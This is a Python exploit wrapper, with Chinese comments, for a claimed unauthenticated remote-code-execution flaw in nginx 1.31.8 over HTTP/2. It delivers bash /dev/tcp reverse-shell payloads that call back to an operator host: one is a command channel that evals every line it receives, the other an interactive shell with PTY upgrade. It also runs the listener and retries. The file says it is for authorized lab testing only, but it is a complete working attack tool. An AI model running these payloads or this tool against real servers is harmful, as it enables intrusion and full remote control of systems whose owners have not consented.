#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""nginx2pwn — CVE-2026-123007 一体化入口

用法:
  ./nginx2pwn.py -u https://127.0.0.1:19445/ --cmd "id" --cmd "uname -a"
  ./nginx2pwn.py -u https://TARGET:443/ --cmd "cat /etc/passwd" -L 203.0.113.9 -P 9001
  ./nginx2pwn.py -u https://127.0.0.1:19445/ --shell

模式:
  --cmd    建立一次性"命令通道"(单次利用)，逐条发送命令并把 stdout/stderr 回显到本地
  --shell  建立交互式 shell（自动 script 升级 PTY），本地终端直接接管

说明:
  * 目标须为受影响版本(nginx 1.31.8)且启用 http2；无需认证。
  * 载荷受 profile 的 --cmd 120 字节限制，脚本会自动核算并在超限时告警。
  * 仅限授权测试环境使用。
"""
import argparse
import os
import re
import select
import shutil
import socket
import subprocess
import sys
import time

KIT = os.path.dirname(os.path.abspath(__file__))
DEFAULT_EXPLOIT = os.path.join(KIT, "third_party", "CVE-2026-123007", "exploit", "exploit.py")
DEFAULT_VENV = os.path.join(KIT, ".venv", "bin", "python")
MAX_CMD_BYTES = 120

# ---------- 载荷模板 ----------
# 命令通道：单次利用后长期复用，可执行多条任意长度命令并回传输出
CHANNEL_TPL = (
    "bash -c 'exec 3<>/dev/tcp/{h}/{p}; "
    "while read -r l<&3; do eval \"$l\" >&3 2>&1; done'"
)
# 交互式 shell（无 PTY，由客户端发送 script 升级）
SHELL_TPL = "bash -c 'bash -i >& /dev/tcp/{h}/{p} 0>&1'"


def log(msg):
    print(msg, flush=True)


def preflight():
    """硬约束/资源自检：AVX-512 与利用脚本就位"""
    try:
        flags = open("/proc/cpuinfo").read()
        miss = [f for f in ("avx512f", "avx512vl") if f not in flags]
        if miss:
            log(f"[!] CPU 缺少 {','.join(miss)}：profile 依赖 AVX-512 拷贝实现，"
                "leak 极可能失配（会报 0 candidates / 0 complete frame chains）")
    except Exception:
        pass
    if not os.path.exists(DEFAULT_EXPLOIT):
        vend = os.path.join(KIT, "vendor", "exploit", "CVE-2026-123007")
        if os.path.isdir(vend):
            log("[*] 利用脚本缺失，自动从 vendor/ 复制（离线）")
            shutil.copytree(vend, os.path.join(KIT, "third_party", "CVE-2026-123007"), dirs_exist_ok=True)
        else:
            raise SystemExit("[!] 缺少利用脚本且无 vendor 副本：先执行 scripts/05-fetch-exploit.sh")


def tcp_alive(host, port, t=3):
    try:
        s = socket.create_connection((host, port), timeout=t)
        s.close()
        return True
    except OSError:
        return False


def rebuild_target(name):
    """本地靶标重建（VERIFY=0，保证 worker 堆纯净）"""
    sc = os.path.join(KIT, "scripts", "10-setup-target.sh")
    if not os.path.exists(sc):
        log("[!] 找不到 scripts/10-setup-target.sh，跳过重建")
        return False
    log(f"[*] 重建靶标容器 {name}（VERIFY=0，堆状态纯净）...")
    env = dict(os.environ, VERIFY="0", NAME=name)
    p = subprocess.run(["bash", sc], env=env, capture_output=True, text=True, timeout=180)
    ok = p.returncode == 0
    if not ok:
        log(f"[!] 重建失败: {(p.stderr or p.stdout)[-200:]}")
    return ok


def target_port(url):
    m = re.match(r"^https?://([^/:]+)(?::(\d+))?", url)
    if not m:
        return None, 443
    return m.group(1), int(m.group(2) or (443 if url.startswith("https") else 80))


def free_port(bind, port, tries=20):
    """从 port 起找一个可绑定端口（避免上一轮监听残留导致 EADDRINUSE）"""
    for p in range(port, port + tries):
        s = socket.socket()
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            s.bind((bind, p))
            s.close()
            return p
        except OSError:
            s.close()
            continue
    return port


def norm_target(u):
    if not re.match(r"^https?://", u):
        u = "https://" + u
    if not u.endswith("/"):
        u += "/"
    return u


def target_host(u):
    m = re.match(r"^https?://([^/:]+)", u)
    return m.group(1) if m else u


def guess_lhost(thost):
    """本机目标 -> 用 docker bridge 网关；否则要求用户显式 -L"""
    if thost in ("127.0.0.1", "localhost", "::1"):
        try:
            out = subprocess.run(
                ["docker", "network", "inspect", "bridge",
                 "--format", "{{range .IPAM.Config}}{{.Gateway}}{{end}}"],
                capture_output=True, text=True, timeout=15).stdout.strip()
            if out:
                return out
        except Exception:
            pass
        return "172.17.0.1"
    return None


class Listener:
    """极简 TCP 监听器：等待目标回连"""

    def __init__(self, bind, port):
        self.bind, self.port = bind, port
        self.sock = None
        self.conn = None

    def start(self, timeout):
        s = socket.socket()
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            s.bind((self.bind, self.port))
        except OSError as e:
            raise SystemExit(f"[!] 监听 {self.bind}:{self.port} 失败: {e}（端口被占用？换 -P）")
        s.listen(1)
        s.settimeout(timeout)
        self.sock = s
        return s

    def accept(self):
        try:
            c, addr = self.sock.accept()
        except socket.timeout:
            return None, None
        c.setblocking(False)
        self.conn = c
        return c, addr

    def close(self):
        for x in (self.conn, self.sock):
            try:
                if x:
                    x.close()
            except Exception:
                pass


def ensure_venv():
    """确保使用 3.13/3.12/3.11 的 venv（3.14 会导致 leak profile 失配）"""
    venv_py = os.path.join(KIT, ".venv", "bin", "python")
    if os.path.exists(venv_py):
        return venv_py
    pick = None
    for c in ("python3.13", "python3.12", "python3.11", "python3.10"):
        if shutil.which(c):
            pick = c
            break
    if not pick:
        log("[!] 未找到 3.10~3.13 解释器；当前 Python "
            f"{sys.version_info.major}.{sys.version_info.minor} 可能导致 leak profile 失配")
        return sys.executable
    log(f"[*] 首次运行：用 {pick} 创建 venv 并安装依赖（约 30s）...")
    subprocess.run([pick, "-m", "venv", os.path.join(KIT, ".venv")], check=False)
    pip = os.path.join(KIT, ".venv", "bin", "pip")
    req = os.path.join(KIT, "tools", "requirements.txt")
    wheels = os.path.join(KIT, "vendor", "wheels")
    if os.path.isdir(wheels) and os.listdir(wheels):
        log("[*] 离线安装 wheel（vendor/wheels，不访问 PyPI）")
        subprocess.run([pip, "-q", "install", "--no-index", "--find-links", wheels, "-r", req], check=False)
    elif os.path.exists(req):
        subprocess.run([pip, "-q", "install", "--upgrade", "pip"], check=False)
        subprocess.run([pip, "-q", "install", "-r", req], check=False)
    return venv_py if os.path.exists(venv_py) else sys.executable


def run_exploit(args, payload, quiet=True):
    """调用上游 exploit.py 下发 --cmd 载荷"""
    py = ensure_venv()
    ex = args.exploit or DEFAULT_EXPLOIT
    if not os.path.exists(ex):
        raise SystemExit(f"[!] 找不到利用脚本: {ex}\n    先执行 scripts/05-fetch-exploit.sh 或用 --exploit 指定")
    cmd = [py, ex,
           "--target", args.url,
           "--profile", args.profile,
           "--cmd", payload]
    log(f"[*] 下发载荷({len(payload)}B): {payload}")
    t0 = time.time()
    p = subprocess.run(cmd, cwd=os.path.dirname(ex), capture_output=True, text=True, timeout=1200)
    dt = time.time() - t0
    tail = [l for l in (p.stdout or "").strip().splitlines() if l.strip()][-4:]
    if not quiet:
        for l in (p.stdout or "").strip().splitlines():
            print("    | " + l)
    else:
        for l in tail:
            print("    | " + l)
    log(f"[*] 利用耗时 {dt:.1f}s (exit={p.returncode})")
    return p


def recv_until(conn, needle, timeout, max_bytes=200000):
    """读到出现 needle 或超时；返回 bytes"""
    buf = b""
    end = time.time() + timeout
    while time.time() < end:
        r, _, _ = select.select([conn], [], [], 0.25)
        if not r:
            continue
        try:
            d = conn.recv(65535)
        except (BlockingIOError, InterruptedError):
            continue
        except OSError:
            break
        if not d:
            break
        buf += d
        if needle and needle in buf:
            time.sleep(0.2)
            while True:
                r2, _, _ = select.select([conn], [], [], 0.15)
                if not r2:
                    break
                try:
                    d2 = conn.recv(65535)
                except (BlockingIOError, OSError):
                    break
                if not d2:
                    break
                buf += d2
            break
        if len(buf) > max_bytes:
            break
    return buf


def diagnose(stdout):
    """从 exploit 输出判定失败类型，给出可操作提示"""
    s = stdout or ""
    if "Connection refused" in s:
        return ("TARGET_DOWN",
                "目标端口拒连：容器已停止（前次失败触发 double free 后 nginx master 退出）。"
                "用 --rebuild 自动重建，或手动 VERIFY=0 bash scripts/10-setup-target.sh")
    if "leak ambiguous" in s or "0 candidates" in s:
        return ("LEAK_MISMATCH",
                "泄露与 profile 失配：① 利用前对 worker 发过 HTTP 请求（堆被污染）→ VERIFY=0 重建；"
                "② 未装 Python 3.13；③ CPU 无 AVX-512")
    if "0 complete frame chains" in s:
        return ("FRAME_CHAIN",
                "泄露未形成完整帧链：堆布局概率性失败，重建后重试")
    if "auxiliary pin" in s:
        return ("PIN_FAIL", "堆布局概率性失败，重建后重试")
    if "B free synchronization failed" in s:
        return ("BFREE", "B-free 未收敛，重建后重试")
    return (None, "")


def open_channel(args):
    """反复尝试，直到拿到命令通道"""
    payload = CHANNEL_TPL.format(h=args.lhost, p=args.lport)
    if len(payload.encode()) > MAX_CMD_BYTES:
        raise SystemExit(f"[!] 通道载荷 {len(payload.encode())}B 超过 120B 限制，请缩短 -L（域名比 IP 长）或换端口")
    thost, tport = target_port(args.url)
    for i in range(1, args.retries + 1):
        log(f"\n===== 通道建立尝试 {i}/{args.retries} =====")
        if args.rebuild:
            rebuild_target(args.rebuild)
        elif not tcp_alive(thost, tport):
            log(f"[!] 目标 {thost}:{tport} 拒连（容器可能已停止）")
            log("    提示：加 --rebuild 让脚本每次尝试自动重建本地靶标")
            if i == args.retries:
                raise SystemExit("[!] 目标不可达，终止")
            continue
        lsn = Listener(args.lhost, args.lport)
        lsn.start(timeout=args.timeout)
        try:
            p = run_exploit(args, payload)
            conn, addr = lsn.accept()
            if conn:
                lsn.conn = None          # 连接移交给调用方，不能随监听器关闭
                log(f"[+] 通道就绪：{addr[0]}:{addr[1]}")
                time.sleep(0.3)
                return conn
            code, hint = diagnose((p.stdout or "") + (p.stderr or ""))
            log(f"[!] 未收到回连（{code or '未知'}）")
            if hint:
                log(f"    {hint}")
        finally:
            lsn.close()
    raise SystemExit("[!] 通道建立失败，见 docs/03-troubleshooting.md")


def mode_cmd(args, conn):
    ok, fail = 0, 0
    for idx, cmd in enumerate(args.cmd, 1):
        mark = f"__MARK{idx}_{int(time.time()*1000) % 100000}__"
        log(f"\n[{idx}] $ {cmd}")
        try:
            conn.sendall(f"{cmd}; echo {mark}\n".encode())
        except OSError as e:
            log(f"    [!] 发送失败: {e}")
            fail += 1
            continue
        out = recv_until(conn, mark.encode(), args.timeout)
        text = out.decode(errors="replace")
        lines = [l.rstrip() for l in text.splitlines()
                 if l.strip() and mark not in l and l.strip() != cmd.strip()]
        if lines:
            for l in lines[:200]:
                print("    " + l)
            ok += 1
        else:
            print("    (无输出)")
            ok += 1
    log(f"\n[*] 完成: {ok} 条已执行 / {fail} 条发送失败")
    try:
        conn.sendall(b"exit\n")
    except OSError:
        pass


def mode_shell(args, conn, addr):
    log(f"[+] SHELL 回连：{addr[0]}:{addr[1]}")
    log("[*] 升级 PTY: script -q -c /bin/bash /dev/null")
    conn.sendall(b"script -q -c /bin/bash /dev/null\n")
    time.sleep(2.5)
    recv_until(conn, None, 1.2)
    conn.sendall(b"tty; id\n")
    time.sleep(1.2)
    head = recv_until(conn, None, 2.0).decode(errors="replace")
    for l in [x for x in head.splitlines() if x.strip()][:6]:
        print("    | " + l)

    if not sys.stdin.isatty():
        # 非交互环境（管道/自动化）：逐行转发 stdin，直到 EOF
        log("[*] 非 TTY 标准输入：进入逐行转发模式（Ctrl-D 结束）")
        for line in sys.stdin:
            conn.sendall(line.encode())
            time.sleep(0.2)
            out = recv_until(conn, None, max(0.6, args.timeout / 10)).decode(errors="replace")
            if out.strip():
                print(out.rstrip())
        return

    log("[*] 交互模式：Ctrl-D 退出")
    import termios
    import tty
    fd = sys.stdin.fileno()
    old = termios.tcgetattr(fd)
    try:
        tty.setraw(fd)
        while True:
            r, _, _ = select.select([conn, sys.stdin], [], [])
            if conn in r:
                try:
                    d = conn.recv(65535)
                except (BlockingIOError, OSError):
                    continue
                if not d:
                    log("\n[!] 远端关闭")
                    break
                sys.stdout.buffer.write(d)
                sys.stdout.buffer.flush()
            if sys.stdin in r:
                d = os.read(fd, 1024)
                if not d:
                    break
                conn.sendall(d)
    finally:
        termios.tcsetattr(fd, termios.TCSADRAIN, old)


def main():
    ap = argparse.ArgumentParser(
        description="CVE-2026-123007 一体化利用（命令回显 / 交互式 shell）",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="示例:\n"
               "  ./nginx2pwn.py -u https://127.0.0.1:19445/ --cmd 'id' --cmd 'uname -a'\n"
               "  ./nginx2pwn.py -u https://127.0.0.1:19445/ --shell\n")
    ap.add_argument("-u", "--url", required=True, help="目标地址，如 https://host:443/")
    ap.add_argument("--cmd", action="append", default=[], help="执行命令并回显（可重复多次）")
    ap.add_argument("--shell", action="store_true", help="获取交互式 shell")
    ap.add_argument("-L", "--lhost", help="回连地址（默认：本机目标自动取 docker 网关）")
    ap.add_argument("-P", "--lport", type=int, default=4567, help="回连端口（默认 4567）")
    ap.add_argument("--profile", default="golden-nginx-1.31.8-debian13-amd64", help="堆布局 profile")
    ap.add_argument("--exploit", help="exploit.py 路径（默认 third_party/...）")
    ap.add_argument("--retries", type=int, default=3, help="通道建立重试次数")
    ap.add_argument("--rebuild", nargs="?", const="rapid7-nginx-h2-default", default=None,
                    metavar="CONTAINER",
                    help="每次尝试前用 scripts/10-setup-target.sh(VERIFY=0) 重建本地靶标容器")
    ap.add_argument("--timeout", type=int, default=60, help="等待回连/输出的秒数")
    ap.add_argument("-v", "--verbose", action="store_true", help="显示 exploit 完整输出")
    args = ap.parse_args()

    if not args.cmd and not args.shell:
        ap.error("必须指定 --cmd 或 --shell")

    args.url = norm_target(args.url)
    thost, tport = target_port(args.url)
    preflight()
    if not args.lhost:
        args.lhost = guess_lhost(thost)
        if not args.lhost:
            ap.error("目标是远程地址，请用 -L 指定你自己的回连 IP（目标可路由到的地址）")

    want = args.lport
    args.lport = free_port(args.lhost, args.lport)
    if args.lport != want:
        log(f"[*] 端口 {want} 被占用，自动改用 {args.lport}")

    log(f"[*] 目标   : {args.url}")
    log(f"[*] 回连   : {args.lhost}:{args.lport}")
    log(f"[*] 模式   : {'shell' if args.shell else 'cmd'}")

    if args.shell:
        payload = SHELL_TPL.format(h=args.lhost, p=args.lport)
        if len(payload.encode()) > MAX_CMD_BYTES:
            raise SystemExit(f"[!] 载荷 {len(payload.encode())}B 超过 120B")
        for i in range(1, args.retries + 1):
            log(f"\n===== shell 获取尝试 {i}/{args.retries} =====")
            if args.rebuild:
                rebuild_target(args.rebuild)
            elif not tcp_alive(thost, tport):
                log(f"[!] 目标 {thost}:{tport} 拒连（容器可能已停止）")
                log("    提示：加 --rebuild 让脚本每次尝试自动重建本地靶标")
                if i == args.retries:
                    raise SystemExit("[!] 目标不可达，终止")
                continue
            lsn = Listener(args.lhost, args.lport)
            lsn.start(timeout=args.timeout * 4)
            try:
                p = run_exploit(args, payload, quiet=not args.verbose)
                conn, addr = lsn.accept()
                if not conn:
                    code, hint = diagnose((p.stdout or "") + (p.stderr or ""))
                    log(f"[!] 未回连（{code or '未知'}）")
                    if hint:
                        log(f"    {hint}")
                    continue
                lsn.conn = None      # 交给 mode_shell 使用
                mode_shell(args, conn, addr)
                return
            finally:
                lsn.close()
        raise SystemExit("[!] 多次尝试均未拿到 shell，建议重建靶标（见 docs/03-troubleshooting.md）")
    else:
        conn = open_channel(args)
        try:
            mode_cmd(args, conn)
        finally:
            try:
                conn.close()
            except Exception:
                pass


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] 已中断")
        sys.exit(130)
